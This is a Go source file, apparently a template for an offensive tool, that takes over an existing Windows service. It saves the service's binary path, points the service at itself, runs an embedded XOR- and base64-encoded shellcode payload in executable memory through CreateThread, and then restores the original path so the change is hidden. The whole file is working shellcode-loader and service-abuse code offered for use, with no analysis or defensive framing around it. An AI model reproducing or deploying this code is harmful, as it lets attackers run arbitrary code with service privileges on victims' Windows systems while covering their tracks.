//go:build windows

package main

import (
	"encoding/base64"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"syscall"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/svc"
	"golang.org/x/sys/windows/svc/mgr"
)

const serviceName = __SERVICE_NAME__
const encodedPayload = `__PAYLOAD_ENCODED__`

type backup struct {
	Service   string `json:"service"`
	BinaryPath string `json:"binary_path"`
}

type serviceHandler struct{}

var (
	kernel32 = windows.NewLazySystemDLL("kernel32.dll")
	rtlMoveMemory = kernel32.NewProc("RtlMoveMemory")
	createThread = kernel32.NewProc("CreateThread")
)

func decodePayload() ([]byte, error) {
	blob, err := base64.StdEncoding.DecodeString(encodedPayload)
	if err != nil {
		return nil, err
	}
	if len(blob) < 2 {
		return nil, errors.New("embedded payload is invalid")
	}
	payload := make([]byte, len(blob)-1)
	for i := range payload {
		payload[i] = blob[i+1] ^ blob[0]
	}
	return payload, nil
}

func executePayload() error {
	payload, err := decodePayload()
	if err != nil {
		return err
	}
	address, err := windows.VirtualAlloc(
		0, uintptr(len(payload)), windows.MEM_COMMIT|windows.MEM_RESERVE, windows.PAGE_READWRITE,
	)
	if err != nil {
		return err
	}
	rtlMoveMemory.Call(
		address,
		uintptr(unsafe.Pointer(&payload[0])),
		uintptr(len(payload)),
	)
	var old uint32
	if err := windows.VirtualProtect(address, uintptr(len(payload)), windows.PAGE_EXECUTE_READ, &old); err != nil {
		return err
	}
	thread, _, callErr := createThread.Call(0, 32<<20, address, 0, 0x00010000, 0)
	if thread == 0 {
		return callErr
	}
	windows.WaitForSingleObject(windows.Handle(thread), windows.INFINITE)
	windows.CloseHandle(windows.Handle(thread))
	return nil
}

func (h *serviceHandler) Execute(
	_ []string,
	requests <-chan svc.ChangeRequest,
	changes chan<- svc.Status,
) (bool, uint32) {
	changes <- svc.Status{State: svc.StartPending, WaitHint: 10000}
	done := make(chan error, 1)
	go func() {
		done <- executePayload()
	}()
	changes <- svc.Status{
		State: svc.Running, Accepts: svc.AcceptStop | svc.AcceptShutdown,
	}
	for {
		select {
		case request := <-requests:
			switch request.Cmd {
			case svc.Interrogate:
				changes <- request.CurrentStatus
			case svc.Stop, svc.Shutdown:
				return false, 0
			}
		case err := <-done:
			if err != nil {
				return true, 1
			}
			return false, 0
		}
	}
}

func openService(access uint32) (*mgr.Service, error) {
	scm, err := windows.OpenSCManager(nil, nil, windows.SC_MANAGER_CONNECT)
	if err != nil {
		return nil, err
	}
	defer windows.CloseServiceHandle(scm)
	name, err := windows.UTF16PtrFromString(serviceName)
	if err != nil {
		return nil, err
	}
	handle, err := windows.OpenService(scm, name, access)
	if err != nil {
		return nil, err
	}
	return &mgr.Service{Name: serviceName, Handle: handle}, nil
}

func setBinaryPath(service *mgr.Service, path string) error {
	pathPointer, err := windows.UTF16PtrFromString(path)
	if err != nil {
		return err
	}
	return windows.ChangeServiceConfig(
		service.Handle,
		windows.SERVICE_NO_CHANGE,
		windows.SERVICE_NO_CHANGE,
		windows.SERVICE_NO_CHANGE,
		pathPointer,
		nil, nil, nil, nil, nil, nil,
	)
}

func backupPath() (string, error) {
	root, err := os.UserCacheDir()
	if err != nil {
		return "", err
	}
	directory := filepath.Join(root, "Killshot")
	if err := os.MkdirAll(directory, 0o700); err != nil {
		return "", err
	}
	return filepath.Join(directory, serviceName+"-binpath.json"), nil
}

func saveBackup(path string) error {
	state, err := backupPath()
	if err != nil {
		return err
	}
	data, err := json.Marshal(backup{Service: serviceName, BinaryPath: path})
	if err != nil {
		return err
	}
	return os.WriteFile(state, data, 0o600)
}

func restoreFromBackup() error {
	state, err := backupPath()
	if err != nil {
		return err
	}
	data, err := os.ReadFile(state)
	if err != nil {
		return err
	}
	var saved backup
	if err := json.Unmarshal(data, &saved); err != nil {
		return err
	}
	if saved.Service != serviceName || saved.BinaryPath == "" {
		return errors.New("service backup is invalid")
	}
	service, err := openService(windows.SERVICE_CHANGE_CONFIG)
	if err != nil {
		return err
	}
	defer service.Close()
	if err := setBinaryPath(service, saved.BinaryPath); err != nil {
		return err
	}
	return os.Remove(state)
}

func waitStopped(service *mgr.Service) error {
	deadline := time.Now().Add(20 * time.Second)
	for {
		status, err := service.Query()
		if err != nil {
			return err
		}
		if status.State == svc.Stopped {
			return nil
		}
		if time.Now().After(deadline) {
			return errors.New("service did not stop within 20 seconds")
		}
		time.Sleep(250 * time.Millisecond)
	}
}

func runParent() error {
	executable, err := os.Executable()
	if err != nil {
		return err
	}
	access := uint32(
		windows.SERVICE_QUERY_CONFIG |
			windows.SERVICE_CHANGE_CONFIG |
			windows.SERVICE_QUERY_STATUS |
			windows.SERVICE_START |
			windows.SERVICE_STOP,
	)
	service, err := openService(access)
	if err != nil {
		return err
	}
	defer service.Close()
	config, err := service.Config()
	if err != nil {
		return err
	}
	if err := saveBackup(config.BinaryPathName); err != nil {
		return err
	}
	status, err := service.Query()
	if err != nil {
		return err
	}
	if status.State != svc.Stopped {
		if _, err := service.Control(svc.Stop); err != nil && err != windows.ERROR_SERVICE_NOT_ACTIVE {
			return err
		}
		if err := waitStopped(service); err != nil {
			return err
		}
	}
	temporaryPath := syscall.EscapeArg(executable) + " --service-child"
	if err := setBinaryPath(service, temporaryPath); err != nil {
		return err
	}
	restored := false
	defer func() {
		if !restored {
			_ = setBinaryPath(service, config.BinaryPathName)
		}
	}()
	startErr := service.Start()
	time.Sleep(2 * time.Second)
	restoreErr := setBinaryPath(service, config.BinaryPathName)
	if startErr != nil {
		return startErr
	}
	if restoreErr != nil {
		return restoreErr
	}
	restored = true
	state, err := backupPath()
	if err == nil {
		_ = os.Remove(state)
	}
	fmt.Printf("[+] Service %s started with embedded payload; original binPath restored\n", serviceName)
	return nil
}

func main() {
	child := flag.Bool("service-child", false, "run as the configured Windows service")
	restore := flag.Bool("restore", false, "restore the original service binPath")
	flag.Parse()
	var err error
	switch {
	case *restore:
		err = restoreFromBackup()
	case *child:
		err = svc.Run(serviceName, &serviceHandler{})
	default:
		err = runParent()
	}
	if err != nil {
		fmt.Fprintln(os.Stderr, "[-]", err)
		os.Exit(1)
	}
}
